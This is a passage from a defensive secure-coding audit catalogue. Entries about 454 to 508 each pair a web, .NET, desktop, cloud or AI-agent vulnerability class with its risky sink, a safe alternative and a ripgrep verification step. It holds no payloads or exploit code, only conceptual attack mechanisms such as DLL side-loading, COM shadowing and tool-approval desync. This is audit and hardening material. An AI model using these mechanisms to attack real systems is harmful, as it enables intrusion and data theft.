    - **Sink -> Safe Alternative:** `reflection.Register(s)` in prod -> Disable reflection in prod builds, cap `MaxRecvMsgSize`, and validate fields with `protovalidate`.
    - **Verify:** `rg -n "reflection\.Register|MaxRecvMsgSize" src/`
455. **WebSocket Cross-Site Hijacking & Frame Auth Omission** `[HIGH | Broken Access Control]`
    - **Flaw:** Cookie-authenticated WebSocket upgrades omitting `Origin` checks—or skipping per-frame authorization after handshake—allow cross-origin session hijacking.
    - **Sink -> Safe Alternative:** Permissive `CheckOrigin` returning `true` -> Enforce exact `Origin` allowlists, bind ephemeral handshake tokens, and re-check auth per privileged message.
    - **Verify:** `rg -n "CheckOrigin|verifyClient|allowedOrigins" src/`
456. **HTTP/2 Cleartext (H2C) Downgrade & Stream Reset Flooding** `[HIGH | Denial of Service, Broken Access Control]`
    - **Flaw:** Forwarding `Upgrade: h2c` across proxies bypasses edge HTTP inspection, while unbounded `RST_STREAM` churn triggers server CPU exhaustion.
    - **Sink -> Safe Alternative:** Unsanitized `Upgrade` headers / uncapped streams -> Strip `h2c` upgrade headers at proxies, cap `MAX_CONCURRENT_STREAMS`, and apply HTTP/2 rapid-reset patches.
    - **Verify:** Inspect proxy `Upgrade` rules and TLS/HTTP2 library patch levels.
457. **HTTP/3 0-RTT API State Replay** `[HIGH | State Desynchronization, Broken Access Control]`
    - **Flaw:** Proxying HTTP/3 `Early-Data: 1` requests into state-mutating API endpoints enables silent request duplication before handshake completion.
    - **Sink -> Safe Alternative:** Routing 0-RTT `POST`/`PUT`/`DELETE` requests -> Return `425 Too Early` for non-idempotent requests carrying `Early-Data: 1`.
    - **Verify:** Audit CDN/reverse-proxy 0-RTT settings and origin `Early-Data` middleware.
458. **OAuth 2.0/OIDC Code Substitution, PKCE Downgrade, Device-Code Phishing & Missing Refresh Rotation** `[CRITICAL | Broken Access Control, Credential Access]`
    - **Flaw:** Optional PKCE, unvalidated `state`/redirect URIs, unrestricted device-code grants, and static refresh tokens expose authorization codes and long-lived sessions.
    - **Sink -> Safe Alternative:** Implicit flow / optional `code_challenge` / non-rotating refresh tokens -> Enforce OAuth 2.1 Authorization Code + `PKCE S256`, exact `redirect_uri` + `state`/`nonce` validation, refresh-token rotation with reuse revocation, and tight device-code policies.
    - **Verify:** Audit OAuth client/IdP metadata for `S256` enforcement, exact redirect matching, and refresh-token rotation.
459. **Web Cache Deception via Path Normalization Mismatch** `[HIGH | Information Disclosure, State Desynchronization]`
    - **Flaw:** Extension-based CDN caching combined with permissive backend path normalization stores authenticated dynamic responses under public static cache keys.
    - **Sink -> Safe Alternative:** Extension-heuristic edge caching -> Cache strictly via explicit origin `Cache-Control: public` headers and set `Cache-Control: private, no-store` on dynamic user endpoints.
    - **Verify:** Audit CDN caching policies and inspect `Cache-Control` headers on authenticated routes.
460. **Host Header Routing & Password-Reset Link Poisoning** `[HIGH | Injection, Broken Access Control]`
    - **Flaw:** Deriving password-reset links or tenant routing from untrusted `Host` / `X-Forwarded-Host` headers enables link poisoning and cache/routing confusion.
    - **Sink -> Safe Alternative:** `req.headers.host` in URL builders -> Construct external links solely from static server config (`PUBLIC_BASE_URL`) and enforce strict proxy `ALLOWED_HOSTS`.
    - **Verify:** `rg -n "X-Forwarded-Host|headers\.host|getHost\(" src/`
461. **High-Concurrency Race Conditions & TOCTOU (Coupons, Balances, MFA Limits)** `[HIGH | State Desynchronization, Business Logic]`
    - **Flaw:** Non-atomic check-then-update DB flows allow parallel requests to double-spend balances, reuse single-use coupons, or exceed OTP attempt budgets.
    - **Sink -> Safe Alternative:** Separate `SELECT` check + `UPDATE` -> Atomic conditional updates (`WHERE balance >= amt AND used = false`), unique constraints, or `SELECT ... FOR UPDATE` row locks.
    - **Verify:** Audit ledger, redemption, and MFA-verify handlers for transactional atomicity.
462. **Mass Assignment & Auto-Binding Overwriting Privileged Model Fields** `[HIGH | Broken Access Control, Tampering]`
    - **Flaw:** Binding full HTTP request bodies directly to ORM models allows callers to overwrite internal attributes (`role`, `isAdmin`, `orgId`, `verified`).
    - **Sink -> Safe Alternative:** `Model.update(req.body)` -> Project explicit allowlisted DTO fields via schema validators (`zod`, `strong_parameters`, `@InitBinder` allowlists).
    - **Verify:** `rg -n "\.(update|create)\(req\.body" src/`
463. **Dangling CNAME Subdomain Takeover** `[HIGH | Security Misconfiguration, Tampering]`
    - **Flaw:** Orphaned DNS `CNAME`/`ALIAS` records pointing to unclaimed cloud/SaaS services allow external actors to provision the target resource and serve content under your subdomain.
    - **Sink -> Safe Alternative:** Out-of-band cloud deletion leaving active DNS records -> Remove DNS entries *before* tearing down endpoints and run periodic DNS-to-asset ownership audits.
    - **Verify:** Cross-check authoritative DNS records against active cloud/SaaS resource inventories.
464. **Business Logic Invariant Violations (Negative Quantities, Workflow Skipping, Rounding Arbitrage)** `[HIGH | Business Logic, Insecure Design]`
    - **Flaw:** Accepting negative quantities, client-supplied prices, skipped workflow states, or inconsistent rounding violates core transactional invariants.
    - **Sink -> Safe Alternative:** Client-trusted totals / stateless step handlers -> Lookup authoritative server prices, enforce `qty > 0`, validate server-side state-machine transitions, and compute in integer minor units.
    - **Verify:** Audit order/refund/workflow endpoints for positive domain bounds and explicit state transition checks.
465. **Rate-Limit Key Bypass via Header Spoofing & Path Casing Drift** `[MEDIUM | Broken Access Control, Security Misconfiguration]`
    - **Flaw:** Keying limiters on unverified `X-Forwarded-For` headers or unnormalized URL paths lets callers bypass throttling by altering headers or path case.
    - **Sink -> Safe Alternative:** Trusting raw `X-Forwarded-For` or unnormalized URLs -> Configure explicit `trusted_proxies` hop counts, canonicalize route paths, and key limits on both account ID and verified client IP.
    - **Verify:** Audit gateway and middleware rate-limiter configurations (`trust proxy`, key extractors).
466. **Server-Side Includes (SSI) & Edge Side Includes (ESI) Injection** `[HIGH | Injection, Execution]`
    - **Flaw:** Enabling SSI/ESI directive parsing on dynamic pages containing user input allows injected tags to trigger unauthorized subrequests or header/cookie exposure.
    - **Sink -> Safe Alternative:** Global `ssi on` / unguarded `ESI/1.0` processing -> Disable SSI/ESI on user-controllable responses and HTML-encode dynamic output.
    - **Verify:** Audit web server and CDN configs for `ssi on` or `Surrogate-Control` ESI directives.
467. **HTTP Parameter Pollution (HPP)** `[MEDIUM | Input Validation, State Desynchronization]`
    - **Flaw:** Duplicate query/form parameters receive conflicting precedence across WAFs, proxies, and app frameworks, causing validation checks and handlers to inspect different values.
    - **Sink -> Safe Alternative:** Ambiguous string-or-array parameter access -> Enforce strict scalar schema types (reject duplicate keys where single values apply) across proxy and app layers.
    - **Verify:** Audit query/body parsers for implicit array coercion on scalar parameters.
468. **SMTP & Email Header Injection via Web Forms** `[MEDIUM | Injection]`
    - **Flaw:** Concatenating raw user strings containing CR/LF sequences into `Subject`, `From`, or `Reply-To` headers injects arbitrary recipients or MIME parts.
    - **Sink -> Safe Alternative:** Raw string-built SMTP headers -> Use structured mail libraries (`nodemailer`, `EmailMessage`, MimeKit) and explicitly reject `\r`/`\n` in header fields.
    - **Verify:** `rg -n "(Subject|Reply-To|From).*req\." src/`
469. **Cross-Window `postMessage` Wildcard & Origin-Regex Bypass** `[HIGH | Broken Access Control, Injection]`
    - **Flaw:** Dispatching messages with `"*"` targetOrigin or validating `event.origin` via substring/unanchored regexes leaks data or exposes message handlers to untrusted pages.
    - **Sink -> Safe Alternative:** `postMessage(data, "*")` / `origin.includes(...)` -> Specify explicit target origin URLs and enforce exact `event.origin === EXPECTED_ORIGIN` equality.
    - **Verify:** `rg -n "postMessage|addEventListener\(['\"]message" src/`
470. **Service Worker Over-Broad Scope & Persistent Cache Hijacking** `[HIGH | Broken Access Control, Tampering]`
    - **Flaw:** Registering Service Workers over `/` alongside user-uploaded scripts or mutable responses allows persistent offline script hijacking across future visits.
    - **Sink -> Safe Alternative:** Broad root registration with dynamic `importScripts` -> Restrict worker scope, disallow untrusted `importScripts`, serve workers with short `Cache-Control`, and trigger `Clear-Site-Data` on logout.
    - **Verify:** Audit `serviceWorker.register` paths, `Service-Worker-Allowed` headers, and worker fetch handlers.
471. **MIME / Content-Type Sniffing Confusion** `[MEDIUM | Security Misconfiguration, Injection]`
    - **Flaw:** Serving user files without `X-Content-Type-Options: nosniff`, `Content-Disposition: attachment`, and an isolated origin allows browsers to sniff active HTML/JS content.
    - **Sink -> Safe Alternative:** Missing `nosniff` on same-origin upload routes -> Enforce `X-Content-Type-Options: nosniff`, `Content-Disposition: attachment`, and separate sandboxed asset domains.
    - **Verify:** Inspect HTTP security header middleware and storage bucket response headers.
472. **Mutation XSS (mXSS) & DOM Clobbering** `[HIGH | Injection, Tampering]`
    - **Flaw:** Sanitizer-browser DOM re-serialization mismatches (`innerHTML` / SVG/MathML parsing) mutate sanitized HTML, while named DOM elements (`id`/`name`) shadow uninitialized JS globals.
    - **Sink -> Safe Alternative:** Outdated sanitizers + `innerHTML` + implicit globals -> Use up-to-date DOMPurify (or `Element.setHTML()`), enforce Trusted Types CSP (`require-trusted-types-for 'script'`), and avoid implicit global lookups.
    - **Verify:** `rg -n "innerHTML|outerHTML|dangerouslySetInnerHTML" src/` and check CSP Trusted Types policies.
473. **SameSite Cookie `Lax`-POST Edge Cases & CSRF Token Fixation** `[MEDIUM | Broken Access Control, State Desynchronization]`
    - **Flaw:** Relying exclusively on `SameSite=Lax` (which allows top-level GETs and short browser POST-redirect windows) or non-rotated CSRF tokens leaves state-changing requests exposed.
    - **Sink -> Safe Alternative:** `SameSite=Lax` alone on sensitive forms -> Pair `SameSite=Lax`/`Strict` with per-session cryptographic CSRF tokens, `Sec-Fetch-Site` origin checks, and strict `POST`/`PUT`/`DELETE` verbs.
    - **Verify:** Inspect `Set-Cookie` attributes and CSRF middleware token rotation on authentication.
474. **Open-Redirect Chaining to Token Leakage** `[MEDIUM | Broken Access Control, Information Disclosure]`
    - **Flaw:** Unvalidated `next`/`redirect_uri` parameters accepting external hosts, protocol-relative URLs, or backslash schemes leak OAuth codes or session tokens via redirects.
    - **Sink -> Safe Alternative:** `res.redirect(req.query.next)` -> Validate parsed URLs strictly against local relative paths (no `//` or `\`) or fixed allowlisted callback URLs.
    - **Verify:** `rg -n "res\.redirect\(|sendRedirect\(|Redirect\(" src/`

---

### DOMAIN 2 ADDENDUM: .NET, JVM & Modern Desktop Ecosystem Flaws (Entries 475-486)

**Addendum Quick-Audit Checklist:**
- [ ] Replace `BinaryFormatter`/`TypeNameHandling`, restrict `Path.Combine`, convert `Process.Start` to `ArgumentList`, and gate `Assembly.LoadFrom`.
- [ ] Audit Windows DLL search flags (`LOAD_LIBRARY_SEARCH_SYSTEM32`), directory ACLs, DCOM HKCU shadowing, and installer custom-action impersonation.
- [ ] Verify Authenticode timestamps, macOS Hardened Runtime (`codesign`), Java JNDI/RMI protections, and WebView2 host-object origins.

475. **.NET `BinaryFormatter`, `NetDataContractSerializer` & `Json.NET TypeNameHandling` Unsafe Type Resolution** `[CRITICAL | Insecure Deserialization, Execution]`
    - **Flaw:** Polymorphic .NET deserializers instantiate arbitrary assembly-qualified types embedded in untrusted streams, leading to object-graph gadget execution.
    - **Sink -> Safe Alternative:** `BinaryFormatter`, `NetDataContractSerializer`, `TypeNameHandling.All/Auto` -> Replace with `System.Text.Json` or `JsonSerializerSettings { TypeNameHandling = TypeNameHandling.None }`.
    - **Verify:** `rg -n "BinaryFormatter|NetDataContractSerializer|TypeNameHandling|ObjectStateFormatter" src/`
476. **DPAPI `LocalMachine` vs. `CurrentUser` Scope Misuse & Weak Static Entropy** `[HIGH | Cryptographic Failure, Information Disclosure]`
    - **Flaw:** Encrypting user secrets with `DataProtectionScope.LocalMachine` and null/hardcoded entropy allows any local user on the machine to decrypt protected blobs.
    - **Sink -> Safe Alternative:** `ProtectedData.Protect(bytes, null, DataProtectionScope.LocalMachine)` -> Use `DataProtectionScope.CurrentUser` with unique per-secret entropy, Windows Credential Manager, or certificate-wrapped ASP.NET Core Data Protection.
    - **Verify:** `rg -n "DataProtectionScope\.LocalMachine|ProtectedData\.Protect" src/`
477. **`Path.Combine` Root-Override Traversal Traps** `[HIGH | Input Validation, Broken Access Control]`
    - **Flaw:** `Path.Combine(baseDir, userPath)` silently discards `baseDir` whenever `userPath` begins with a leading slash or drive root, escaping intended sandbox folders.
    - **Sink -> Safe Alternative:** `Path.Combine(root, userInput)` -> Reject `Path.IsPathFullyQualified(userInput)`, canonicalize with `Path.GetFullPath()`, and verify prefix containment with trailing separator.
    - **Verify:** `rg -n "Path\.Combine\(" src/`
478. **Windows `Process.Start` Shell & Argument Splitting Flaws** `[HIGH | Injection, Execution]`
    - **Flaw:** Launching processes with `UseShellExecute = true`, `cmd.exe /c`, or concatenated `Arguments` strings introduces shell metacharacter and quote-splitting injection.
    - **Sink -> Safe Alternative:** `UseShellExecute = true` / string `Arguments` -> Set `UseShellExecute = false`, execute binaries directly, and populate arguments individually via `ProcessStartInfo.ArgumentList.Add(...)`.
    - **Verify:** `rg -n "Process\.Start|UseShellExecute|Arguments\s*=" src/`
479. **.NET `Assembly.LoadFrom` & `Type.GetType` Untrusted Code Loading** `[CRITICAL | Execution, Supply Chain Compromise]`
    - **Flaw:** Passing untrusted file paths or type strings into `Assembly.LoadFrom` or `Type.GetType` loads unsigned DLLs or instantiates unintended framework types.
    - **Sink -> Safe Alternative:** `Assembly.LoadFrom(userPath)` / `Type.GetType(userType)` -> Load assemblies strictly from read-only signed app directories and resolve allowed plugin types via explicit dictionary allowlists.
    - **Verify:** `rg -n "Assembly\.Load(From|File)?|Type\.GetType|Activator\.CreateInstance" src/`
480. **Windows DLL Search Order & Side-Loading via Missing Safe-Load Flags or Writable App Directories** `[HIGH | Privilege Escalation, Defense Evasion]`
    - **Flaw:** Unqualified `LoadLibrary` calls without safe search directories—or non-admin-writable application folders—let local attackers plant forged DLLs loaded by privileged apps/services.
    - **Sink -> Safe Alternative:** Unqualified `LoadLibrary("x.dll")` / permissive app ACLs -> Enforce `SetDefaultDllDirectories(LOAD_LIBRARY_SEARCH_SYSTEM32)`, use `LoadLibraryEx` safe flags, and restrict app folders to `SYSTEM`/`Administrators` write access.
    - **Verify:** Audit folder ACLs (`icacls "C:\Program Files\<App>"`) and `rg -n "LoadLibrary|DllImport" src/`.
481. **COM / DCOM CLSID `HKCU` Registration Shadowing & Permissive Launch ACLs** `[HIGH | Privilege Escalation, Broken Access Control]`
    - **Flaw:** Elevated COM clients reading merged `HKCR` prioritize user-writable `HKCU\Software\Classes\CLSID` over `HKLM`, while loose DCOM Launch/Access ACLs expose local/remote activation.
    - **Sink -> Safe Alternative:** Default elevated COM activation / permissive DCOM AppID ACLs -> Restrict high-integrity COM lookups away from `HKCU` (`CoInitializeSecurity` + `CLSCTX` scoping) and harden DCOM `LaunchPermission` ACLs.
    - **Verify:** Audit elevated COM server usage and read-only DCOM AppID security descriptors.
482. **Installer (MSI/NSIS/InnoSetup) Custom-Action Privilege Elevation & Working-Directory Binary Planting** `[HIGH | Privilege Escalation, Execution]`
    - **Flaw:** Privileged installers loading DLLs from current working directories or executing unisolated `%TEMP%` custom actions enable local elevation during installation or repair.
    - **Sink -> Safe Alternative:** Writable `%TEMP%` extraction / unquoted `SYSTEM` custom actions -> Isolate temp folders with admin-only ACLs, avoid `SYSTEM` UI prompts, quote paths, and call `SetDefaultDllDirectories` in native bootstrappers.
    - **Verify:** Review installer manifests (`.wxs`/`.nsi`/`.iss`) and run static MSI validation (`ICE` checks).
483. **Code-Signing Omission, Expired Chains & Missing Timestamp Verification** `[MEDIUM | Supply Chain Compromise, Tampering]`
    - **Flaw:** Unsigned installers/binaries or auto-updaters skipping Authenticode chain, publisher, and RFC 3161 timestamp validation allow tampered updates.
    - **Sink -> Safe Alternative:** Unsigned builds or unchecked updater downloads -> Sign every executable/DLL/installer with RFC 3161 timestamps and enforce strict publisher + revocation checks in updaters.
    - **Verify:** `signtool verify /pa /all <binary.exe>`
484. **macOS Hardened Runtime Disabled & Permissive Entitlements (`disable-library-validation`)** `[HIGH | Defense Evasion, Privilege Escalation]`
    - **Flaw:** Disabling Hardened Runtime or granting `com.apple.security.cs.disable-library-validation` / `allow-dyld-environment-variables` allows unsigned library injection into privileged TCC contexts.
    - **Sink -> Safe Alternative:** `disable-library-validation: true` entitlements -> Enable Hardened Runtime (`codesign --options runtime`), enforce notarization, and remove permissive `cs.*` exceptions.
    - **Verify:** `codesign -dv --entitlements - /Applications/<App>.app`
485. **Java Desktop Classpath Hijacking, RMI Registry Exposure & Unvalidated JNDI Lookups** `[CRITICAL | Execution, Broken Access Control]`
    - **Flaw:** Wildcard/relative classpaths in writable directories, exposed RMI registries without filters, or unvalidated `InitialContext.lookup()` URIs permit remote/local classloading.
    - **Sink -> Safe Alternative:** `-cp ./*` / unauthenticated RMI / unchecked `ctx.lookup(uri)` -> Pin absolute read-only JAR paths, bind RMI over TLS + `ObjectInputFilter`, and enforce local `java:comp/env` JNDI allowlists with `trustURLCodebase=false`.
    - **Verify:** `rg -n "InitialContext|Naming\.lookup|LocateRegistry" src/` and inspect launcher scripts.
486. **WinForms / WPF / WebView2 Unsafe Script Bridges & Clipboard Trust Flaws** `[HIGH | Injection, Broken Access Control]`
    - **Flaw:** Exposing `.NET` host objects to arbitrary origins via `AddHostObjectToScript` / `ObjectForScripting` or trusting raw clipboard HTML/objects bridges web content to desktop OS execution.
    - **Sink -> Safe Alternative:** Unrestricted host-object bridges -> Gate `AddHostObjectToScript` strictly behind pinned HTTPS origin checks, validate JSON IPC messages, and treat clipboard payloads as untrusted plaintext.
    - **Verify:** `rg -n "AddHostObjectToScript|ObjectForScripting|ExecuteScriptAsync|Clipboard\.Get" src/`

---

### SYSTEMIC, RESOURCE EXHAUSTION, LIFECYCLE, RPC & SUPPLY-HANDOFF ADDENDUM (Entries 487-508)

487. **Decompression & Representation Amplification Bombs** `[HIGH | Denial of Service, Unchecked Allocation]`
    - **Flaw:** Size validation checks compressed archive/payload size or raw file bytes rather than post-decompression output, SVG/XML entity expansion, or image `width * height` pixel allocations.
    - **Sink -> Safe Alternative:** Unbounded `gunzip`/`unzip`/image-decode buffers -> Wrap readers in streaming post-expansion byte caps (`io.LimitReader`) and validate decoded image dimensions and entry counts prior to allocation.
    - **Verify:** Inspect archive/image upload parsers and upstream body-limit middlewares (`AUDIT-RESOURCE-EXHAUSTION-AND-AVAILABILITY.md`).

488. **Unbounded Buffered State, Metrics Cardinality & Handle Leaks** `[HIGH | Denial of Service, Resource Exhaustion]`
    - **Flaw:** Buffering entire streams/out-of-order frames before validation, tagging Prometheus metrics/cache keys with unbounded request inputs, or omitting `finally`/`defer` cleanup on error paths exhausts heap or FDs globally.
    - **Sink -> Safe Alternative:** Unbounded in-memory buffers / dynamic high-cardinality metric labels -> Stream chunks with strict aggregate caps, restrict metric labels to bounded route enums, and close descriptors/temp dirs in deterministic cleanup blocks.
    - **Verify:** Check HTTP/WebSocket handlers, metrics middleware, and file/subprocess open paths across error branches.

489. **Detached Expensive Work Surviving Client Cancellation & Timeouts** `[MEDIUM | Denial of Service, Resource Exhaustion]`
    - **Flaw:** Request disconnects, gateway timeouts, or authorization failures abort the HTTP response while heavy SQL queries, LLM generations, or background workers continue executing without deadline/cancellation propagation.
    - **Sink -> Safe Alternative:** Orphaned goroutines/Promises/DB queries ignoring request signal -> Propagate `Context`/`AbortSignal`/`CancellationToken` with hard deadlines into every downstream I/O driver and model client.
    - **Verify:** Audit async workers and DB/LLM adapters for propagated cancellation context arguments.

490. **Pre-Authentication Heavy Compute & Quota-Accounting Key Bypasses** `[HIGH | Denial of Service, Authentication Failure]`
    - **Flaw:** Parsing giant compressed payloads or executing costly KDF/signature checks before auth/byte caps—or keying quotas on attacker-controlled headers, path casing, or race-prone counters—bypasses shared rate/cost controls.
    - **Sink -> Safe Alternative:** Unthrottled pre-auth body parsing or mutable `X-Forwarded-For` counters -> Enforce tight pre-auth size gates, verify peer IP/authenticated tenant identity after path normalization, and use atomic quota buckets.
    - **Verify:** Trace auth middleware vs. body parser ordering and inspect rate-limiter key construction.

491. **Synchronized Retry Storms, Poison-Record Head-of-Line Halts & Unsafe Recovery** `[HIGH | Denial of Service, State Desynchronization]`
    - **Flaw:** Downstream timeouts trigger unjittered retry floods, one malformed message stalls a shared queue partition endlessly without DLQ quarantine, or service restart restores unbounded pre-crash queue state.
    - **Sink -> Safe Alternative:** Infinite immediate retries / blocked shared consumers -> Enforce jittered backoff + retry budgets + circuit breakers, bounded-attempt Dead-Letter quarantine, and quota-validated startup recovery.
    - **Verify:** Review queue consumer error handlers, retry policies, and crash-recovery/backfill startup routines.

492. **Multi-Tenant Composite-Key & Namespace Collisions** `[CRITICAL | Broken Access Control, Tampering]`
    - **Flaw:** Cache keys, object storage paths, unique constraints, temporary files, or search document IDs omit `tenant_id` or environment namespace, enabling cross-tenant reads or overwrites despite row-level record owners.
    - **Sink -> Safe Alternative:** Global key patterns (`cache.get("user:" + id)`) -> Scope every cache/object/search/dedup key and unique index explicitly by verified `tenant_id` and environment.
    - **Verify:** Audit cache wrappers, S3/GCS key formatters, and global database unique indexes across dummy tenants.

493. **Derived-Data Index, Cache, Preview & Analytics ACL Drift** `[HIGH | Broken Access Control, Information Disclosure]`
    - **Flaw:** Primary database permissions change or records are deleted without invalidating derived Elasticsearch/vector indexes, thumbnails, RSS feeds, previews, caches, or telemetry views that continue serving stale restricted data.
    - **Sink -> Safe Alternative:** Async eventual-only invalidation / ACL-free secondary indexes -> Propagate synchronous/bounded ACL updates and enforce query-time principal authorization checks on every derived copy.
    - **Verify:** Trace primary record ACL revocation and deletion end-to-end across search, cache, thumbnail, and export endpoints.

494. **ORM `unscoped` / Bypass Client vs. Row-Level Policy Disagreement** `[HIGH | Broken Access Control, State Desynchronization]`
    - **Flaw:** Interactive HTTP routes enforce tenant scopes or PostgreSQL RLS, while raw SQL joins, background workers, reporting views, or service/admin clients use bypass contexts missing tenant filters.
    - **Sink -> Safe Alternative:** Scattered ad-hoc query filters / bypass service clients -> Enforce database-level `FORCE ROW LEVEL SECURITY` with per-transaction tenant variables and audited typed query builders.
    - **Verify:** Search for `unscoped`, raw SQL queries, and background worker database clients lacking session tenant context.

495. **Export Scope Expansion & Import/Restore Authority Confusion** `[HIGH | Broken Access Control, Tampering]`
    - **Flaw:** Bulk exports emit soft-deleted rows, hidden fields, or sibling-tenant objects, while archive imports/restores trust archived owners, IDs, or permissions to overwrite or recreate restricted tenant resources.
    - **Sink -> Safe Alternative:** Unfiltered serialization dumps / raw archive upsert -> Project strictly per-item field/tenant ACLs inside exporters and revalidate caller authority, target tenant, schema, and uniqueness during restore.
    - **Verify:** Inspect export serializers, portability packages, restore handlers, and database migration scripts.

496. **Deletion Tombstone Bypass & Queued-Work Recreation Overruns** `[MEDIUM | Privacy Violation, State Desynchronization]`
    - **Flaw:** Deleted/revoked records remain reachable via unjoined endpoints/indexes or are silently resurrected when in-flight async jobs, retries, or backups finish after deletion committed.
    - **Sink -> Safe Alternative:** Mutable soft-delete flags without async fencing -> Propagate monotonic deletion tombstones checked idempotently inside queued workers, consumers, and restore re-authorization hooks.
    - **Verify:** Check background workers, retry handlers, and undelete/restore paths against concurrent delete transitions.

497. **Feature-Abuse Boolean Oracles via Search, Filter, Sort & Count APIs** `[MEDIUM | Information Disclosure, Broken Access Control]`
    - **Flaw:** Search queries, dynamic sort/filter fields, aggregate counts, or unique constraint errors expose whether confidential cross-tenant values exist or satisfy sensitive predicates.
    - **Sink -> Safe Alternative:** User-driven arbitrary filter/sort ASTs -> Restrict queryable/sortable fields to an explicit non-secret allowlist gated by caller ACLs prior to execution.
    - **Verify:** Inspect search/filter query builders for unrestricted operator nesting (`_contains`, `_regex`, relation dot-paths).

498. **Wildcard API-vs-UI Policy Divergence & Legacy/Half-Finished Feature Paths** `[HIGH | Broken Access Control, Insecure Design]`
    - **Flaw:** Frontends hide disabled controls, workflow steps, or restricted buttons while backend APIs, GraphQL mutations, compatibility routes, or half-finished feature-flagged handlers leave state mutations unguarded.
    - **Sink -> Safe Alternative:** UI-only guards / orphaned beta handlers -> Enforce uniform authorization and state-machine invariants inside shared server domain services across all active routes and flags.
    - **Verify:** Compare router registrations, disabled UI flows, feature flags, and legacy compatibility endpoints (`AUDIT-HUNTING-AND-VALIDATION.md`).

499. **gRPC Streaming, Reflection & Gateway-Transcoded Interceptor Bypass** `[HIGH | Broken Access Control, Authentication Failure]`
    - **Flaw:** Authn/authz interceptors cover unary gRPC endpoints while streaming handlers, individual stream frames, gRPC server reflection, health paths, or HTTP/JSON gateway adapters execute without re-authorization.
    - **Sink -> Safe Alternative:** Unary-only middleware -> Enforce dual unary + stream interceptors, disable reflection in production, and re-verify principal/tenant permissions on long-lived stream messages and transcoding gateways.
    - **Verify:** Inspect server registration, `StreamServerInterceptor` chains, and REST-gateway annotations.

500. **Message-Broker Outbox Commit/Ack Inversion & Out-of-Order State Regression** `[MEDIUM | State Desynchronization, Integrity Violation]`
    - **Flaw:** Consumers acknowledge broker messages before durable DB commit (losing security events), commit before ack without idempotency keys (duplicating effects), or process delayed older events overwriting newer ACL revocations.
    - **Sink -> Safe Alternative:** Unordered fire-and-forget consumers -> Implement transactional outbox/inbox deduplication keyed per tenant/event ID and enforce monotonic version checks before applying state updates.
    - **Verify:** Review broker consumer ack order, retry deduplication, and version/sequence checks (`AUDIT-DATABASES-MESSAGING-AND-PRIVACY.md`).

501. **Control-Plane Event & Correlation-ID Hijack on Shared Buses/Webhooks** `[HIGH | Broken Access Control, Spoofing]`
    - **Flaw:** Message consumers trust body `event_type`/`sender` payloads as admin or provider instructions without verifying channel/signature identity, or reuse predictable webhook/RPC correlation IDs across tenants.
    - **Sink -> Safe Alternative:** Unsigned JSON envelope dispatch / predictable integer correlation -> Verify authenticated source signatures + account/topic bindings and bind operations to CSPRNG correlation tokens.
    - **Verify:** Trace async callback/webhook/broker consumer handlers back to envelope verification and correlation lookup.

502. **Service-Worker Scope Overreach, Offline Cache Bleed & Cross-Tab Auth Stale State** `[HIGH | Broken Access Control, Information Disclosure]`
    - **Flaw:** Misconfigured `Service-Worker-Allowed` scopes or non-partitioned `CacheStorage`/`BroadcastChannel` listeners expose previously authenticated API responses across account switches or logout.
    - **Sink -> Safe Alternative:** Shared origin-wide auth caches without identity keying -> Narrow Service Worker scopes, exclude authenticated state from SW caches, and purge + invalidate `BroadcastChannel`/storage caches on logout or account switch.
    - **Verify:** Audit SW registration scripts, `fetch` event cache policies, and cross-tab auth listeners.

503. **XS-Leak Cross-Origin State Oracles & Missing Isolation Headers** `[MEDIUM | Information Disclosure, Security Misconfiguration]`
    - **Flaw:** Authenticated endpoints leak record presence via cross-origin response size, status/error load callbacks, redirects, or frame-count checks when ambient cookies accompany third-party requests.
    - **Sink -> Safe Alternative:** Cookie-authenticated differential subresources lacking COOP/CORP -> Deploy `COOP: same-origin`, `CORP: same-origin`, `Fetch Metadata` (`Sec-Fetch-Site`) enforcement, and uniform error responses.
    - **Verify:** Audit cross-origin security headers and differential authenticated response paths.

504. **WebAuthn / Passkey Binding Gaps & Account-Linking Identity Collisions** `[HIGH | Authentication Failure, Broken Access Control]`
    - **Flaw:** Passkey assertions skip strict `rpId`/`origin`/`userHandle` checks, or account-linking/invite endpoints attach new IdPs/emails without active-session step-up + bound callback `state` + prior-session invalidation.
    - **Sink -> Safe Alternative:** Unbound IdP link callbacks / incomplete WebAuthn checks -> Validate challenge/RP/origin/ownership cryptographically and enforce fresh step-up + session-bound callback state on linking transitions.
    - **Verify:** Inspect FIDO2/WebAuthn verification helpers and OAuth/email link/invite callback handlers.

505. **AI Agent Action-Confirmation Desync & MCP Server/Tool Correlation Confusion** `[HIGH | Privilege Escalation, Broken Access Control]`
    - **Flaw:** User-approved tool invocations mutate arguments across retries/model turns, schema validators coerce aliases differently from dispatch handlers, or ambiguous MCP server/tool/request IDs cross-route responses.
    - **Sink -> Safe Alternative:** Natural-language approval summaries / unnamespaced tool routing -> Bind approvals cryptographically to canonical tool + args + single-use nonce and route MCP strictly via authenticated session + namespaced server/tool + `request_id`.
    - **Verify:** Audit HITL approval serialization, dispatcher canonicalization, and MCP client request-correlation tables (`AUDIT-AI-LLM-AND-DATA-SYSTEMS.md`).

506. **Cloud Overlay Precedence Drift & Outage Fail-Open Identity Fallback** `[HIGH | Security Misconfiguration, Authentication Failure]`
    - **Flaw:** Environment overlays or dev Helm values silently override production auth/TLS/tenant gates, or temporary credential/policy-service outages fall back silently to unauthenticated or wildcard execution modes.
    - **Sink -> Safe Alternative:** Unvalidated base manifests / fail-open fallback branches -> Audit final rendered manifests per environment and enforce fail-closed startup/reconnect behavior when credentials or mesh policies fail.
    - **Verify:** Compare rendered Helm/Kustomize/Terraform configs across dev/staging/prod (`AUDIT-CLOUD-NATIVE-AND-KUBERNETES.md`).

507. **FFI Layout/Ownership Mismatch, Cross-ABI Unwind UB & Helper File TOCTOU** `[HIGH | Memory Corruption, Privilege Escalation]`
    - **Flaw:** Foreign bindings disagree on byte-vs-element lengths, struct alignment, or cross-ABI panics/exceptions, or privileged local helpers validate file paths before opening writable symlinks/junctions separately.
    - **Sink -> Safe Alternative:** Unchecked `extern` boundaries / path-based helper file ops -> Align `#[repr(C)]` ABIs, trap panics cleanly at FFI edges, authenticate IPC via `SO_PEERCRED`/`auditToken`, and use descriptor-relative no-follow handles (`openat`).
    - **Verify:** Review FFI declarations, `unsafe` blocks, and helper file/IPC handlers (`AUDIT-DESKTOP-AND-BINARIES.md`).

508. **Build-to-Promotion Digest Substitution & Rollback-Unprotected Updates** `[HIGH | Supply Chain Compromise, Tampering]`
    - **Flaw:** Release signing/promotion resolves mutable tags or build artifacts instead of immutable `@sha256:` digests, PR caches bleed into release runners, or signed updaters skip version/channel/rollback checks.
